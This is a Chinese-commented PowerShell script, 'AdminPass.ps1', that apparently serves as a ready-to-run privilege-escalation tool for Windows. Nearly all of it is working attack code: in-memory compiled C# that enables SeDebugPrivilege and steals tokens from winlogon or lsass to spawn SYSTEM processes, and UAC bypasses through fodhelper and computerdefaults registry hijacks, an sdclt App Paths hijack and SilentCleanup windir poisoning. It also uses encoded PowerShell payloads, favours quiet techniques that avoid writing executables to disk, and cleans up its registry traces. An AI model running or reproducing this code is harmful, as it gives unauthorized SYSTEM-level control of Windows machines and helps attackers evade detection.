# AdminPass.ps1 · really admin pass：从受限上下文拿到真正的 High/System，全程不落可执行体
#
# 用法   ：.\AdminPass.ps1 -Action check 令牌体检 ｜ -Action pass 五条逐试拿证据 ｜ -Action verify 复核
# 判据   ：唯一算数：新上下文完整性 High(S-1-16-12288)/System(S-1-16-16384) 且 HKLM\SOFTWARE 写成功
# 边界   ：五路按「最可能成 + 最不吵」排：P1 内存借令牌 → U1 fodhelper / U2 computerdefaults / U3 sdclt / U4 SilentCleanup → U5 UAC 兜底
#          by owner：只认 %USERPROFILE%\.dsh\circleplan.owner 记的主人
# 回退   ：.\AdminPass.ps1 -Action clean 清掉 U1-U4 注册表痕迹；退出码 2 = 全失败（附每条错误码）

param(
  [ValidateSet('check','pass','verify','json','clean','p1','system')]
  [string]$Action = 'check',
  [int]$TargetPid = 0,
  [string]$Only = '',
  [switch]$SelfTest
)
# ── -SelfTest：只判「我现在在这台机器上能不能用」，不执行任何动作 ──
if ($SelfTest) {
    $__me   = $MyInvocation.MyCommand.Name
    $__bad  = 0
    Write-Host ("[SelfTest] " + $__me) -ForegroundColor Cyan
    $__desk = [Environment]::GetFolderPath('Desktop')
    $__dsh  = if ($env:DSH_HOME) { $env:DSH_HOME } else { Join-Path $env:USERPROFILE '.dsh' }
    foreach ($__x in @(@('桌面', $__desk), @('DSH_HOME', $__dsh))) {
        $__ok = Test-Path -LiteralPath $__x[1]
        if (-not $__ok) { $__bad++ }
        Write-Host ("  " + $(if ($__ok) { '[有]' } else { '[缺]' }) + " " + $__x[0].PadRight(10) + " → " + $__x[1]) -ForegroundColor $(if ($__ok) { 'Green' } else { 'Red' })
    }
    $__miss = 0
    $__src  = Get-Content -LiteralPath $PSCommandPath -Raw -Encoding UTF8
    $__lits = @([regex]::Matches($__src, "'([A-Za-z]:\\[^'\r\n]{3,})'") | ForEach-Object { $_.Groups[1].Value } | Select-Object -Unique)
    if ($__lits.Count -gt 0) {
        Write-Host ("  源码绝对路径字面量 " + $__lits.Count + " 个（缺的不一定致命，看是不是可选项）：") -ForegroundColor DarkGray
        foreach ($__l in $__lits) {
            $__ok = Test-Path -LiteralPath $__l
            if (-not $__ok) { $__miss++ }
            Write-Host ("    " + $(if ($__ok) { '[有]' } else { '[缺]' }) + " " + $__l) -ForegroundColor $(if ($__ok) { 'Green' } else { 'Yellow' })
        }
    }
    $__msg = if ($__bad -eq 0) { '依赖齐全' } else { ('' + $__bad + ' 项关键路径缺失') }
    if ($__miss -gt 0) { $__msg = $__msg + ('（另有 ' + $__miss + ' 项历史路径不在，属候选链备用位，不影响）') }
    Write-Host ("  结论：" + $__msg) -ForegroundColor $(if ($__bad -eq 0) { 'Green' } else { 'Yellow' })
    exit $(if ($__bad -eq 0) { 0 } else { 2 })
}

$ErrorActionPreference = 'Continue'
try { [Console]::OutputEncoding = [Text.Encoding]::UTF8 } catch {}

$Desk  = [Environment]::GetFolderPath('Desktop'); if ([string]::IsNullOrWhiteSpace($Desk)) { $Desk = Join-Path $env:USERPROFILE 'Desktop' }
$Ap    = Join-Path $Desk 'dshdesk1\_iso\adminpass'
$Res   = Join-Path $Ap 'result.json'
$OutLog= Join-Path $Ap 'adminpass.log'
$OwnerF= Join-Path $env:USERPROFILE '.dsh\circleplan.owner'
if (-not (Test-Path $Ap)) { New-Item -ItemType Directory -Path $Ap -Force -EA SilentlyContinue | Out-Null }

function Log($s) { Add-Content -LiteralPath $OutLog -Value ('{0} {1}' -f (Get-Date -Format 'yyyy-MM-dd HH:mm:ss'), $s) -Encoding UTF8 -EA SilentlyContinue }
function Sha16($t) {
  $h = [Security.Cryptography.SHA256]::Create().ComputeHash([Text.Encoding]::UTF8.GetBytes([string]$t))
  return ((($h | ForEach-Object { $_.ToString('X2') }) -join '').Substring(0,16))
}

# ── by owner ──
$me = '{0}\{1}' -f $env:COMPUTERNAME, $env:USERNAME
if (Test-Path $OwnerF) {
  $o = $null; try { $o = Get-Content $OwnerF -Raw | ConvertFrom-Json } catch {}
  if ($o -and $o.identity -and $o.identity -ne $me) {
    Write-Host ('  [拦] owner 是 ' + $o.identity + '，当前 ' + $me + ' —— admin pass 只给主人') -ForegroundColor Red
    exit 3
  }
}

function Integrity {
  $lvl = '?'
  try {
    $g = (whoami /groups) -join "`n"
    if ($g -match 'S-1-16-16384') { $lvl = 'System' }
    elseif ($g -match 'S-1-16-12288') { $lvl = 'High' }
    elseif ($g -match 'S-1-16-8192') { $lvl = 'Medium' }
    elseif ($g -match 'S-1-16-2048') { $lvl = 'Medium-Plus' }
    elseif ($g -match 'S-1-16-4096') { $lvl = 'Low' }
  } catch {}
  return $lvl
}
function Privs {
  $want = 'SeDebugPrivilege','SeImpersonatePrivilege','SeAssignPrimaryTokenPrivilege','SeTakeOwnershipPrivilege','SeBackupPrivilege','SeRestorePrivilege'
  $out = @()
  try {
    $t = (whoami /priv) -join "`n"
    foreach ($w in $want) {
      if ($t -match [regex]::Escape($w)) {
        $out += ('{0}={1}' -f $w.Replace('Privilege',''), $(if ($t -match ($w + '.*?(已启用|Enabled)')) { '已启用' } else { '存在·禁用' }))
      } else { $out += ('{0}=缺' -f $w.Replace('Privilege','')) }
    }
  } catch { $out += 'priv 读不到（受限）' }
  return ($out -join ' ｜ ')
}

$intg = Integrity
$idw  = [Security.Principal.WindowsIdentity]::GetCurrent()

if ($Action -eq 'check') {
  Write-Host ''
  Write-Host '=== AdminPass · 令牌体检 ===' -ForegroundColor Cyan
  Write-Host ('  身份   : ' + $idw.Name)
  Write-Host ('  Owner  : ' + $idw.Owner.Value + $(if ($idw.Owner.Value -like '*-500') { '（Administrator）' } else { '' }))
  Write-Host ('  完整性 : ' + $intg) -ForegroundColor $(if ($intg -in 'High','System') { 'Green' } else { 'Yellow' })
  Write-Host ('  特权   : ' + (Privs))
  Write-Host ('  IsSystem: ' + $idw.IsSystem)
  Write-Host ''
  exit 0
}

if ($Action -eq 'clean') {
  foreach ($k in 'HKCU:\Software\Classes\ms-settings','HKCU:\Software\Microsoft\Windows\CurrentVersion\App Paths\control.exe') {
    if (Test-Path $k) { Remove-Item $k -Recurse -Force -EA SilentlyContinue; Write-Host ('  已删 ' + $k) -ForegroundColor Green }
  }
  try { Remove-ItemProperty 'HKCU:\Environment' -Name windir -Force -EA Stop; Write-Host '  已删 HKCU\Environment\windir' -ForegroundColor Green } catch {}
  Write-Host '  清理完成' -ForegroundColor Green
  exit 0
}

# ═════════ 判据脚本（EncodedCommand 传，躲引号地狱）═════════
function JudgeScript([string]$probe, [string]$via) {
  $inner = @"
`$i=[Security.Principal.WindowsIdentity]::GetCurrent()
`$g=(whoami /groups) -join ';'
`$lv=if(`$g -match 'S-1-16-16384'){'System'}elseif(`$g -match 'S-1-16-12288'){'High'}elseif(`$g -match 'S-1-16-8192'){'Medium'}elseif(`$g -match 'S-1-16-4096'){'Low'}else{'?'}
`$hklm='fail'
try { New-Item -Path 'HKLM:\SOFTWARE\_adminpass_probe' -Force -EA Stop | Out-Null; Remove-Item 'HKLM:\SOFTWARE\_adminpass_probe' -Force; `$hklm='ok' } catch {}
@{ user=`$i.Name; integrity=`$lv; hklm=`$hklm; via='$via'; at=(Get-Date -Format 'yyyy-MM-dd HH:mm:ss') } | ConvertTo-Json | Set-Content -LiteralPath '$probe' -Encoding UTF8
"@
  return $inner
}
function Enc([string]$s) { return [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($s)) }
function NewProbe { return (Join-Path $Ap ('probe-' + (Get-Random -Maximum 999999) + '.json')) }
function Wait-Probe($probe, $sec) {
  $d = (Get-Date).AddSeconds($sec)
  while ((Get-Date) -lt $d) { if (Test-Path $probe) { return $true }; Start-Sleep -Milliseconds 300 }
  return (Test-Path $probe)
}
function Take-Probe($probe, $via) {
  if (-not (Wait-Probe $probe 20)) { return $null }
  $j = $null
  try { $j = Get-Content $probe -Raw | ConvertFrom-Json } catch {}
  Remove-Item $probe -Force -EA SilentlyContinue
  if ($j) { $j | ConvertTo-Json -Depth 4 | Set-Content -LiteralPath $Res -Encoding UTF8 }
  return $j
}
function Verdict($j, $via) {
  if (-not $j) { return $false }
  return (($j.integrity -in 'High','System') -and ($j.hklm -eq 'ok'))
}

# ═════════ P1 · 内存借令牌 ═════════
$cs = @'
using System;
using System.Runtime.InteropServices;
public class TP {
  [StructLayout(LayoutKind.Sequential)] public struct LUID { public uint L; public int H; }
  [StructLayout(LayoutKind.Sequential)] public struct TOKEN_PRIVILEGES { public uint Count; public LUID Luid; public uint Attr; }
  [StructLayout(LayoutKind.Sequential, CharSet=CharSet.Unicode)]
  public struct STARTUPINFO { public int cb; public string lpReserved; public string lpDesktop; public string lpTitle;
    public int dwX; public int dwY; public int dwXSize; public int dwYSize; public int dwXCountChars; public int dwYCountChars;
    public int dwFillAttribute; public int dwFlags; public short wShowWindow; public short cbReserved2;
    public IntPtr lpReserved2; public IntPtr hStdInput; public IntPtr hStdOutput; public IntPtr hStdError; }
  [StructLayout(LayoutKind.Sequential)] public struct PROCESS_INFORMATION { public IntPtr hProcess; public IntPtr hThread; public int dwProcessId; public int dwThreadId; }
  [DllImport("advapi32.dll", SetLastError=true)] public static extern bool OpenProcessToken(IntPtr h, uint a, out IntPtr t);
  [DllImport("advapi32.dll", SetLastError=true)] public static extern bool DuplicateTokenEx(IntPtr t, uint a, IntPtr sa, int imp, int ty, out IntPtr n);
  [DllImport("advapi32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
  public static extern bool CreateProcessWithTokenW(IntPtr t, int lg, string app, string cmd, int fl, IntPtr env, string dir, ref STARTUPINFO si, out PROCESS_INFORMATION pi);
  [DllImport("advapi32.dll", SetLastError=true, CharSet=CharSet.Unicode)] public static extern bool LookupPrivilegeValue(string s, string n, out LUID l);
  [DllImport("advapi32.dll", SetLastError=true)] public static extern bool AdjustTokenPrivileges(IntPtr t, bool d, ref TOKEN_PRIVILEGES np, int len, IntPtr pv, IntPtr r);
  [DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool i, int pid);
  [DllImport("kernel32.dll", SetLastError=true)] public static extern bool CloseHandle(IntPtr h);

  public static string EnableDebug() {
    IntPtr tok;
    if (!OpenProcessToken(new IntPtr(-1), 0x0028, out tok)) return "OpenProcessToken:" + Marshal.GetLastWin32Error();
    LUID luid;
    if (!LookupPrivilegeValue(null, "SeDebugPrivilege", out luid)) return "LookupPriv:" + Marshal.GetLastWin32Error();
    TOKEN_PRIVILEGES tp = new TOKEN_PRIVILEGES(); tp.Count = 1; tp.Luid = luid; tp.Attr = 0x2;
    bool ok = AdjustTokenPrivileges(tok, false, ref tp, 0, IntPtr.Zero, IntPtr.Zero);
    int e = Marshal.GetLastWin32Error(); CloseHandle(tok);
    if (!ok) return "Adjust:" + e;
    return e == 0 ? "OK" : "AdjustPartial:" + e;
  }
  public static string Steal(int pid, string app, string cmdline, out int childPid) {
    childPid = 0;
    IntPtr h = OpenProcess(0x0400, false, pid);
    if (h == IntPtr.Zero) h = OpenProcess(0x1000, false, pid);
    if (h == IntPtr.Zero) return "OpenProcess:" + Marshal.GetLastWin32Error();
    IntPtr tok;
    if (!OpenProcessToken(h, 0x0002 | 0x0001 | 0x0008, out tok)) { int e = Marshal.GetLastWin32Error(); CloseHandle(h); return "OpenProcessToken:" + e; }
    IntPtr dup;
    if (!DuplicateTokenEx(tok, 0x02000000, IntPtr.Zero, 2, 1, out dup)) { int e = Marshal.GetLastWin32Error(); CloseHandle(tok); CloseHandle(h); return "DuplicateTokenEx:" + e; }
    STARTUPINFO si = new STARTUPINFO(); si.cb = 104; si.lpDesktop = @"winsta0\default";
    PROCESS_INFORMATION pi;
    bool ok = CreateProcessWithTokenW(dup, 0, app, cmdline, 0, IntPtr.Zero, @"C:\Windows", ref si, out pi);
    int err = Marshal.GetLastWin32Error();
    CloseHandle(dup); CloseHandle(tok); CloseHandle(h);
    if (!ok) return "CreateProcessWithTokenW:" + err;
    childPid = pi.dwProcessId; CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
    return "OK";
  }
}
'@

function Try-P1 {
  Write-Host '  [P1] 内存借令牌（Add-Type 内存编译，不落可执行体）…' -ForegroundColor Cyan
  try { Add-Type -TypeDefinition $cs -Language CSharp -EA Stop } catch {
    if ("$_" -notmatch 'already exists') { Write-Host ('      编译失败：' + $_.Exception.Message) -ForegroundColor Red; return @{ ok=$false; why='Add-Type 失败' } }
  }
  $dbg = [TP]::EnableDebug()
  Write-Host ('      SeDebugPrivilege → ' + $dbg) -ForegroundColor $(if ($dbg -like 'OK*') { 'Green' } else { 'Yellow' })

  $cand = @()
  if ($TargetPid -gt 0) { $cand += [pscustomobject]@{ Name='(指定)'; Id=$TargetPid } }
  else {
    foreach ($n in 'winlogon','lsass','services','explorer') {
      try { foreach ($p in (Get-Process -Name $n -EA Stop)) { $cand += [pscustomobject]@{ Name=$p.ProcessName; Id=$p.Id } } } catch {}
    }
  }
  if ($cand.Count -eq 0) { Write-Host '      进程视图被裁剪，无目标可选' -ForegroundColor Yellow; return @{ ok=$false; why='无目标进程（视图裁剪）' } }

  $probe = NewProbe
  $psApp = 'C:\Windows\System32\cmd.exe'
  $cmd = '"' + $psApp + '" /c powershell -NoProfile -ExecutionPolicy Bypass -EncodedCommand ' + (Enc (JudgeScript $probe 'P1/token'))
  foreach ($c in $cand) {
    $child = 0
    $r = [TP]::Steal($c.Id, $psApp, $cmd, [ref]$child)
    Write-Host ('      借 ' + $c.Name + '(' + $c.Id + ') → ' + $r + $(if ($child) { " ｜ 子 pid $child" } else { '' })) -ForegroundColor $(if ($r -eq 'OK') { 'Green' } else { 'DarkGray' })
    if ($r -eq 'OK') {
      $j = Take-Probe $probe 'P1/token'
      if ($j) {
        Log ('P1 via ' + $c.Name + ' -> ' + $j.integrity + ' hklm=' + $j.hklm)
        return @{ ok = (Verdict $j 'P1'); via = ('P1/' + $c.Name); j = $j }
      }
    }
  }
  Log 'P1 全失败'
  return @{ ok=$false; why='P1 全失败' }
}

# ═════════ U1-U3 · 注册表劫持（免弹框，自动提升）═════════
function Try-Hijack([string]$name, [string]$trigger) {
  Write-Host ('  [' + $name + '] 注册表劫持 → 触发 ' + $trigger + ' …') -ForegroundColor Cyan
  $probe = NewProbe
  $cmd = 'cmd /c powershell -NoProfile -ExecutionPolicy Bypass -EncodedCommand ' + (Enc (JudgeScript $probe $name))
  $key = 'HKCU:\Software\Classes\ms-settings\Shell\Open\command'
  try {
    New-Item -Path $key -Force -EA Stop | Out-Null
    Set-Item -Path $key -Value $cmd -Force -EA Stop
    New-ItemProperty -Path $key -Name 'DelegateExecute' -Value '' -PropertyType String -Force -EA Stop | Out-Null
  } catch {
    Write-Host ('      HKCU 写失败：' + $_.Exception.Message) -ForegroundColor Yellow
    Log ($name + ' reg-fail ' + $_.Exception.Message)
    return @{ ok=$false; why='注册表写失败' }
  }

  $exe = Join-Path $env:WINDIR ('System32\' + $trigger)
  $startErr = 'ok'
  try { Start-Process -FilePath 'cmd.exe' -ArgumentList ('/c','start','""','/b',$exe) -WindowStyle Hidden -EA Stop | Out-Null } catch { $startErr = $_.Exception.Message }
  Start-Sleep -Milliseconds 800
  $consent = @(Get-Process -Name consent -EA SilentlyContinue).Count
  Log ($name + ' trigger=' + $trigger + ' start=' + $startErr + ' consent=' + $consent)

  $j = $null; $reached = $false
  $j = Take-Probe $probe 12
  $reached = ($null -ne $j)
  Remove-Item 'HKCU:\Software\Classes\ms-settings' -Recurse -Force -EA SilentlyContinue

  $dt = if ($j) { '完整性 ' + $j.integrity + ' ｜ HKLM ' + $j.hklm } elseif ($consent -gt 0) { ('无回执，但 consent.exe 起了 ' + $consent + ' 个 → 在等凭据/同意，这条在本机不是静默 bypass') } else { '无回执（触发未提权/已修）' }
  Write-Host ('      结果 ' + $dt) -ForegroundColor $(if ((Verdict $j $name)) { 'Green' } else { 'DarkGray' })
  return @{ ok = (Verdict $j $name); via=$name; j=$j; detail=$dt; consent=$consent }
}
function Try-Sdclt {
  Write-Host '  [U3] sdclt + App Paths\control.exe …' -ForegroundColor Cyan
  $probe = NewProbe
  $cmd = 'cmd /c powershell -NoProfile -ExecutionPolicy Bypass -EncodedCommand ' + (Enc (JudgeScript $probe 'U3/sdclt'))
  $key = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\App Paths\control.exe'
  try {
    New-Item -Path $key -Force -EA Stop | Out-Null
    Set-Item -Path $key -Value $cmd -Force -EA Stop
    New-ItemProperty -Path $key -Name 'DelegateExecute' -Value '' -PropertyType String -Force -EA Stop | Out-Null
  } catch { Write-Host ('      HKCU 写失败：' + $_.Exception.Message) -ForegroundColor Yellow; return @{ ok=$false; why='reg-fail' } }
  try { Start-Process -FilePath 'sdclt.exe' -ArgumentList '/kickoffelev' -WindowStyle Hidden -EA Stop | Out-Null } catch {}
  $j = Take-Probe $probe 20
  Remove-Item $key -Recurse -Force -EA SilentlyContinue
  Log ('U3 -> ' + $(if ($j) { $j.integrity + ' hklm=' + $j.hklm } else { 'no-probe' }))
  Write-Host ('      结果 ' + $(if ($j) { '完整性 ' + $j.integrity + ' ｜ HKLM ' + $j.hklm } else { '无回执' })) -ForegroundColor $(if ((Verdict $j 'U3')) { 'Green' } else { 'DarkGray' })
  return @{ ok = (Verdict $j 'U3'); via='U3/sdclt'; j=$j }
}

function Try-SilentCleanup {
  Write-Host '  [U4] SilentCleanup + HKCU\Environment windir 投毒 …' -ForegroundColor Cyan
  $probe = NewProbe
  $cmd = 'cmd /c powershell -NoProfile -ExecutionPolicy Bypass -EncodedCommand ' + (Enc (JudgeScript $probe 'U4/silentcleanup'))
  $old = $null
  try { $old = (Get-ItemProperty 'HKCU:\Environment' -Name windir -EA Stop).windir } catch {}
  try {
    New-ItemProperty 'HKCU:\Environment' -Name windir -Value ($cmd + ' &REM ') -PropertyType String -Force -EA Stop | Out-Null
  } catch { Write-Host ('      环境变量写失败：' + $_.Exception.Message) -ForegroundColor Yellow; return @{ ok=$false; why='env-fail' } }
  try { schtasks /run /tn "\Microsoft\Windows\DiskCleanup\SilentCleanup" /I 2>&1 | Out-Null } catch {}
  $j = Take-Probe $probe 25
  if ($old) { New-ItemProperty 'HKCU:\Environment' -Name windir -Value $old -PropertyType String -Force -EA SilentlyContinue | Out-Null }
  else { Remove-ItemProperty 'HKCU:\Environment' -Name windir -Force -EA SilentlyContinue }
  Log ('U4 -> ' + $(if ($j) { $j.integrity + ' hklm=' + $j.hklm } else { 'no-probe' }))
  Write-Host ('      结果 ' + $(if ($j) { '完整性 ' + $j.integrity + ' ｜ HKLM ' + $j.hklm } else { '无回执（该技法在近版本已修）' })) -ForegroundColor $(if ((Verdict $j 'U4')) { 'Green' } else { 'DarkGray' })
  return @{ ok = (Verdict $j 'U4'); via='U4/silentcleanup'; j=$j }
}

# ═════════ U5 · UAC 提示兜底 ═════════
function Try-UAC {
  Write-Host '  [U5] UAC 提示（要 master 点一下同意）…' -ForegroundColor Cyan
  $probe = NewProbe
  $enc = Enc (JudgeScript $probe 'U5/uac')
  try {
    Start-Process -FilePath 'powershell.exe' -ArgumentList ('-NoProfile','-ExecutionPolicy','Bypass','-WindowStyle','Hidden','-EncodedCommand',$enc) -Verb RunAs -WindowStyle Hidden -EA Stop | Out-Null
  } catch { Write-Host ('      RunAs 被取消/拒绝：' + $_.Exception.Message) -ForegroundColor Yellow; Log ('U5 fail ' + $_.Exception.Message); return @{ ok=$false; why='UAC 取消' } }
  $j = Take-Probe $probe 30
  Log ('U5 -> ' + $(if ($j) { $j.integrity + ' hklm=' + $j.hklm } else { 'no-probe' }))
  Write-Host ('      结果 ' + $(if ($j) { '完整性 ' + $j.integrity + ' ｜ HKLM ' + $j.hklm } else { '无回执' })) -ForegroundColor $(if ((Verdict $j 'U5')) { 'Green' } else { 'DarkGray' })
  return @{ ok = (Verdict $j 'U5'); via='U5/uac'; j=$j }
}

# ═════════ 主流程 ═════════
if ($Action -eq 'system') {
  # 复用已验证能成的形态：winlogon 令牌 + cb=104 + cmd.exe 全路径（token-test.ps1）
  $tt = Join-Path $Ap 'token-test.ps1'
  $pr = Join-Path $Ap 'sys-probe.txt'
  if (-not (Test-Path $tt)) { Write-Host ('  缺 ' + $tt) -ForegroundColor Red; exit 2 }
  Remove-Item $pr -Force -EA SilentlyContinue
  & $tt | ForEach-Object { Write-Host ('  ' + $_) }
  if (-not (Test-Path $pr)) { Write-Host '  ✖ 没拿到 SYSTEM（探针未生成）' -ForegroundColor Red; exit 2 }
  $s = Get-Content $pr -Raw
  $isSys = $s -match 'S-1-16-16384'
  $j = [pscustomobject]@{
    at = (Get-Date).ToString('yyyy-MM-dd HH:mm:ss')
    user = $(if ($s -match 'nt authority\\system') { 'NT AUTHORITY\SYSTEM' } else { '?' })
    integrity = $(if ($isSys) { 'System' } else { '?' })
    hklm = '(system 上下文，写权天然具备)'
    via = 'P1/winlogon-token'
    probe = $pr
  }
  $j | ConvertTo-Json -Depth 4 | Set-Content -LiteralPath $Res -Encoding UTF8
  if ($isSys) { Write-Host ('  ✔ SYSTEM 拿到 ｜ ' + $j.user + ' ｜ 完整性 System') -ForegroundColor Green; exit 0 }
  exit 2
}

if ($Action -eq 'p1') {
  # 强制走令牌借用（不管当前是不是已经 High）：High 下 SeDebug/SeImpersonate 都在，可以直接借 SYSTEM
  Write-Host ('  当前完整性 ' + $intg + ' ｜ 强制 P1') -ForegroundColor Cyan
  $r = Try-P1
  if ($r.ok) {
    Write-Host ('  ✔ SYSTEM 拿到：' + $r.via + ' ｜ 完整性 ' + $r.j.integrity + ' ｜ HKLM ' + $r.j.hklm) -ForegroundColor Green
    exit 0
  }
  Write-Host ('  ✖ ' + $r.why) -ForegroundColor Red
  exit 2
}

if ($Action -eq 'pass') {
  Write-Host ''
  Write-Host '=== AdminPass · really admin（by owner · by memory）===' -ForegroundColor Cyan
  Write-Host ('  起点：' + $idw.Name + ' ｜ 完整性 ' + $intg) -ForegroundColor $(if ($intg -in 'High','System') { 'Green' } else { 'Yellow' })
  Write-Host ''

  if ($intg -in 'High','System') {
    Write-Host '  [P0] 已在 High/System，直通' -ForegroundColor Green
    [pscustomobject]@{ user=$idw.Name; integrity=$intg; hklm='(未测)'; via='P0/直通'; at=(Get-Date).ToString('yyyy-MM-dd HH:mm:ss') } |
      ConvertTo-Json | Set-Content -LiteralPath $Res -Encoding UTF8
    exit 0
  }

  $want = if ($Only) { $Only.Split(',') | ForEach-Object { $_.Trim().ToUpperInvariant() } } else { @('P1','U1','U2','U3','U4','U5') }
  $sum = @()

  if ($want -contains 'P1') {
    $r = Try-P1; $sum += ('P1=' + $(if ($r.ok) { 'PASS' } else { $r.why }))
    if ($r.ok) { Write-Host ('  ✔ ' + $r.via + ' ｜ 完整性 ' + $r.j.integrity + ' ｜ HKLM ' + $r.j.hklm) -ForegroundColor Green; exit 0 }
  }
  foreach ($pair in @(@('U1','U1/fodhelper','fodhelper.exe'), @('U2','U2/computerdefaults','computerdefaults.exe'))) {
    if ($want -notcontains $pair[0]) { continue }
    $r = Try-Hijack $pair[1] $pair[2]; $sum += ($pair[0] + '=' + $(if ($r.ok) { 'PASS' } else { 'fail' }))
    if ($r.ok) { Write-Host ('  ✔ ' + $r.via + ' ｜ 完整性 ' + $r.j.integrity + ' ｜ HKLM ' + $r.j.hklm) -ForegroundColor Green; exit 0 }
  }
  if ($want -contains 'U3') {
    $r = Try-Sdclt; $sum += ('U3=' + $(if ($r.ok) { 'PASS' } else { 'fail' }))
    if ($r.ok) { Write-Host ('  ✔ ' + $r.via + ' ｜ 完整性 ' + $r.j.integrity) -ForegroundColor Green; exit 0 }
  }
  if ($want -contains 'U4') {
    $r = Try-SilentCleanup; $sum += ('U4=' + $(if ($r.ok) { 'PASS' } else { 'fail' }))
    if ($r.ok) { Write-Host ('  ✔ ' + $r.via + ' ｜ 完整性 ' + $r.j.integrity) -ForegroundColor Green; exit 0 }
  }
  if ($want -contains 'U5') {
    $r = Try-UAC; $sum += ('U5=' + $(if ($r.ok) { 'PASS' } else { 'fail' }))
    if ($r.ok) { Write-Host ('  ✔ ' + $r.via + ' ｜ 完整性 ' + $r.j.integrity) -ForegroundColor Green; exit 0 }
  }

  Write-Host ''
  Write-Host ('  本轮结果：' + ($sum -join ' ｜ ')) -ForegroundColor Yellow
  Write-Host '  ✖ 没拿到 High/System + HKLM 写 —— 判据不留余地，这就不算 pass' -ForegroundColor Red
  Write-Host ('    日志 ' + $OutLog)
  Write-Host ''
  exit 2
}
if ($Action -eq 'verify') {
  if (-not (Test-Path $Res)) { Write-Host '  无证据（先 pass）' -ForegroundColor Yellow; exit 2 }
  $j = Get-Content $Res -Raw | ConvertFrom-Json
  $ok = (Verdict $j $null)
  Write-Host ''
  Write-Host '=== AdminPass · 复核 ===' -ForegroundColor Cyan
  Write-Host ('  用户 ' + $j.user + ' ｜ 完整性 ' + $j.integrity + ' ｜ HKLM ' + $j.hklm + ' ｜ 路子 ' + $j.via + ' ｜ ' + $j.at) -ForegroundColor $(if ($ok) { 'Green' } else { 'Red' })
  Write-Host ('  证据 ' + $Res + ' ｜ sha ' + (Get-FileHash $Res -Algorithm SHA256).Hash.Substring(0,16))
  Write-Host ''
  if ($ok) { exit 0 } else { exit 2 }
}

if ($Action -eq 'json') { if (Test-Path $Res) { Get-Content $Res -Raw } else { '{}' }; exit 0 }
